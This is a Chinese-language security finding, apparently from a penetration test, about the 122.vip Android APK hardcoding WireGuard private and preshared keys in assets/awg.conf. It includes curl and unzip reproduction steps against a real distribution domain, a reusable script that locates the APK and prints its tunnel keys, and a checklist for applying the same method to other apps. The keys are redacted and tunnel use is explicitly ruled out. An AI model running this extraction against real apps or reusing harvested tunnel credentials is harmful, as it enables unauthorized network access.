# 122.vip 官方 Android 客户端 assets/awg.conf 明文硬编码隧道私钥 / 预共享密钥

## 0. 一句话结论
官方 Android 安装包（Flutter 构建）在 `assets/awg.conf` 里明文写死了 WireGuard 私钥、预共享密钥与隧道 Endpoint；该 APK 在自有域分发链上**公网零凭据直链可下载**，解压即得。所有装机者共用同一套密钥，无法按人吊销（只能整包换钥），任何下载者都能离线提取并复用该隧道身份 → 构成凭据泄露，并给「伪造来源 IP 绕过 /api 白名单/回调 IP 白名单」提供了潜在前提。

## 1. 前置条件
- 零凭据：不需要注册、登录、真机、root、jadx/apktool。
- 只需要：出网能力 + `curl` + `unzip` + `file`（可选 `python3` 做 base64 配置解码与密钥形态校验）。
- 全程只读：只下载文件与离线解包，**不建立隧道、不访问隧道端点及其网段**。

## 2. 复现步骤（2026-11-09 实测链路与观测值）

### 2.1 走官方分发链拿到 APK 直链
```bash
# ① 下载引导页（自有域，零凭据）
curl -sk -L -o stage1.html -w '%{http_code} %{size_download}\n' \
  "https://1220038.com/A/2H8CMLVK"
# 观测：HTTP 200，返回应用下载引导页（框架页引用 /A/2H8CMLVK/web.index.php，含 /D/ 与 /I/ 两个下载跳转）

# ② 取框架页配置（APK 直链常被整体 base64 编码，不能直接 grep）
curl -sk -o web.index.php -w '%{http_code} %{size_download}\n' \
  "https://1220038.com/A/2H8CMLVK/web.index.php"
# 观测：HTTP 200，页面 base64 配置块含 app.host=<APP_HOST>
#       与安装包直链 http(s)://<APK_DIST_HOST>/upload/app/<YYYYMMDD>/<buildid>/<ts>.apk
```

### 2.2 下载 APK
```bash
curl -sk -L -o app.apk -w '%{http_code} %{size_download} %{content_type}\n' "<APK直链>"
file app.apk
```
观测值：`HTTP 200 / 62,312,014 字节 / Content-Type: application/octet-stream`；`file` → `Android package (APK)`，Flutter 构建（`lib/arm64-v8a/libflutter.so` + `libapp.so` 约 25MB）。

### 2.3 离线解包，读隧道配置
```bash
unzip -q app.apk -d apk_x
cat apk_x/assets/awg.conf
ls -l apk_x/lib/arm64-v8a/libwg*.so
```
实测 `assets/awg.conf` 结构（密钥已脱敏，原文见现场留证）：
```ini
[Interface]
PrivateKey = <REDACTED_PRIVATE_KEY>      # 44 字符 base64，解码 32B，Curve25519 形态，非占位值

[Peer]
PublicKey    = YASWHIheWIKPMbJt6UmgpGyByZzu4dfpBV2tgvZzVk4=   # 公钥非秘密，保留作服务端指纹
PresharedKey = <REDACTED_PRESHARED_KEY>  # 44 字符 base64，32B
Endpoint     = <TUNNEL_IP>:41238         # 运营商侧隧道端点（第三方资产，勿连）
```
同目录并存：`libwg-go.so`(3,106,728B)、`libwg-quick.so`、`libwg.so`。

### 2.4 一键脚本
见 content 末尾《可复用脚本》。

## 3. 判据

### 3.1 成立（三条同时满足）
1. **密钥形态有效**：`PrivateKey` / `PresharedKey` 为 44 字符 base64，`base64.b64decode` 后 32 字节（WireGuard/Curve25519 密钥长度），且不是全 0 / `xxx` / `changeme` 一类占位值。
2. **运行时真实使用**：同包并存 `libwg-go.so`、`libwg-quick.so`、`libwg.so`（任意 ABI 目录），说明该 `awg.conf` 是 App 运行期真正喂给隧道客户端的参数，而非遗留样例文件。
3. **分发无鉴权**：APK 可从自有域下载链上零凭据直链取得（无 token、无签名 URL、无登录）。

三条均满足 → 「全装机通用的预置隧道凭据泄露」成立。

### 3.2 证伪条件（任一命中即不成立）
- `awg.conf` 内容是占位样例（PrivateKey 全 0 或明显示例字符串）；
- 包里不存在 `libwg-*.so`（配置只是文档/遗留物）；
- APK 无法从公网零凭据取得（必须登录/商店分发/带签名 URL）。

### 3.3 为什么"全装机通用"是关键
密钥写在 APK 静态资源里，所有安装者拿到的是**同一套**私钥 + PSK：
- 私钥即身份，任何下载者都能以"合法客户端"身份接入该隧道端点；
- 无法按人吊销/按人溯源，只能整包换钥（换钥后老版本 App 全部掉线，成本高，所以往往长期不换）；
- `PublicKey` 可以作为跨版本指纹：若后续构建 PublicKey 不变而 PrivateKey 变了，说明只换了客户端侧密钥、服务端未换，仍属同一隧道。

## 4. 影响与边界

### 4.1 已实测（可直接引用）
- 零凭据可取得官方 APK；
- 解包即得明文 PrivateKey / PresharedKey / Endpoint；
- libwg 三库并存，证明为运行期配置。

### 4.2 未验证（不要写成结论）
- 未用该密钥建立任何隧道连接；
- 未访问隧道 Endpoint 及隧道网段，未验证隧道内可达哪些内网/白名单资源；
- 因此**「能否换来源 IP 绕过 /api 回调 IP 白名单」只是待验证假设，不是已证实结论**。若后续在护栏内证实隧道可改写对外来源 IP 并触达受 IP 白名单保护的内网接口，应把本条从 medium 上调。

### 4.3 定级依据
按"预置凭据泄露 + 全装机通用不可吊销"定 medium；影响上限（能否横向到内网/绕过白名单）未验证，不上调。

## 5. 失败时的常见原因
| 现象 | 原因 / 处理 |
|---|---|
| 下载页超时 / 000 | 直连被墙或链路抖动：换出口（平台代理），加 `--http1.1`、串行、`-m 60` |
| `web.index.php` 200 但 grep 不到 `.apk` | 配置被整体 base64 编码：先 base64 解码再 grep；或按页面里的 `app.host` 手动拼 `/upload/app/<date>/...` |
| APK 下载回来 `file` 不是 zip/APK | 拿到的其实是错误页/跳转页：核对 `size_download` 与 `content_type`，跟 `-L` 重定向链 |
| 解包后没有 `assets/awg.conf` | 该构建未启用此隧道，或换了路径：全量搜 `grep -rl -E 'PrivateKey|PresharedKey|Endpoint' apk_x/assets`（也看 `assets/flutter_assets/**`、`res/raw/**`） |
| 有 awg.conf 但值像样例 | 走 3.2 证伪，别硬写 finding |
| 想验证隧道可用性 | **不要做**：Endpoint 属第三方资产，接入即等于用他人身份进入其网络，且会把自身流量暴露到对方隧道段 |

## 6. 可复用脚本
```bash
#!/usr/bin/env bash
# 122.vip 官方 APK -> assets/awg.conf 隧道凭据提取（纯离线，不连隧道）
# 用法: bash 122vip_apk_awg_extract.sh [下载页URL] [输出目录]
set -u
DL="${1:-https://1220038.com/A/2H8CMLVK}"
OUT="${2:-./apk_recon}"
UA="${ARTEX_UA:-Mozilla/5.0}"
mkdir -p "$OUT"

echo "== 1) 下载引导页 =="
curl -sk -L -m 60 -A "$UA" -o "$OUT/stage1.html" \
  -w 'stage1: http=%{http_code} size=%{size_download}\n' "$DL"

echo "== 2) 框架页（配置块常为 base64）=="
curl -sk -m 60 -A "$UA" -o "$OUT/web.index.php" \
  -w 'index : http=%{http_code} size=%{size_download}\n' "$DL/web.index.php"

echo "== 3) 从页面/base64 配置块里挖 .apk 直链 =="
python3 - "$OUT/web.index.php" "$OUT/stage1.html" > "$OUT/apk_url.txt" <<'PY'
import base64, re, sys
pat = re.compile(r'https?://[^\s"\'<>()\\]+\.apk', re.I)
def urls(buf):
    out = {m.group(0) for m in pat.finditer(buf)}
    for m in re.finditer(r'[A-Za-z0-9+/=]{200,}', buf):
        s = m.group(0)
        for pad in ('', '=', '==', '==='):
            try:
                d = base64.b64decode(s + pad, validate=False).decode('utf-8', 'ignore')
                out |= {x.group(0) for x in pat.finditer(d)}
                break
            except Exception:
                continue
    return out
res = set()
for f in sys.argv[1:]:
    try:
        res |= urls(open(f, 'r', errors='ignore').read())
    except OSError:
        pass
for u in sorted(res):
    print(u)
PY
cat "$OUT/apk_url.txt"
APK_URL="$(head -1 "$OUT/apk_url.txt")"
[ -z "$APK_URL" ] && { echo "!! 未挖到 .apk：看 $OUT/web.index.php 的 app.host，按 app.host 拼 /upload/app/..."; exit 1; }

echo "== 4) 下载 APK =="
curl -sk -L -m 300 -A "$UA" -o "$OUT/app.apk" \
  -w 'apk   : http=%{http_code} size=%{size_download} ct=%{content_type}\n' "$APK_URL"
file "$OUT/app.apk"

echo "== 5) 离线解包取隧道配置 =="
rm -rf "$OUT/apk_x"; unzip -q -o "$OUT/app.apk" -d "$OUT/apk_x"
if [ -f "$OUT/apk_x/assets/awg.conf" ]; then
  echo "--- assets/awg.conf ---"; cat "$OUT/apk_x/assets/awg.conf"
else
  echo "!! 无 assets/awg.conf，全量搜："
  grep -rl -E 'PrivateKey|PresharedKey|Endpoint' "$OUT/apk_x/assets" 2>/dev/null | head
fi

echo "== 6) 判据②：运行时隧道的证据（libwg 三库）=="
ls -l "$OUT"/apk_x/lib/*/libwg*.so 2>/dev/null

echo "== 7) 判据①：密钥形态校验（44 字符 base64 == 32B，全 0/单字符=占位）=="
python3 - "$OUT/apk_x/assets/awg.conf" <<'PY'
import base64, re, sys
try:
    t = open(sys.argv[1]).read()
except OSError:
    sys.exit("no awg.conf")
def g(k):
    m = re.search(rf'^\s*{k}\s*=\s*(\S+)\s*$', t, re.M | re.I)
    return m.group(1) if m else None
for k in ("PrivateKey", "PresharedKey", "PublicKey", "Endpoint"):
    v = g(k)
    if not v:
        print(f"{k:12s} MISSING"); continue
    if k.lower().endswith("key"):
        try:
            b = base64.b64decode(v, validate=True)
            ok = "OK(32B)" if len(b) == 32 else f"SUSPECT({len(b)}B)"
            ph = "PLACEHOLDER?" if len(set(v)) <= 2 else ""
            print(f"{k:12s} len={len(v):3d} b64_ok=1 raw={len(b)}B {ok} {ph}")
        except Exception:
            print(f"{k:12s} len={len(v):3d} b64_ok=0  <-- 非合法 base64 / 疑占位")
    else:
        print(f"{k:12s} {v}")
PY
```

## 7. 同类面推广
拿到任一"自有域分发链 → 官方 APK → 内嵌隧道配置"的目标后，按同一套路先做三件事：
1. `unzip -l app.apk | grep -Ei '\.conf$|awg|wireguard|vpn|tunnel'`；
2. `grep -rl -E 'PrivateKey|PresharedKey|Endpoint|psk' apk_x/assets apk_x/res`；
3. `ls apk_x/lib/*/libwg*.so`（有库 = 配置是真在用的）。
注意区分 `awg.conf`（AmneziaWG 常见命名）与普通 `wg0.conf`：两者结构一致，只在混淆参数（Jc/Jmin/Jmax/S1/S2/H1..H4）上不同，凭据提取方式相同。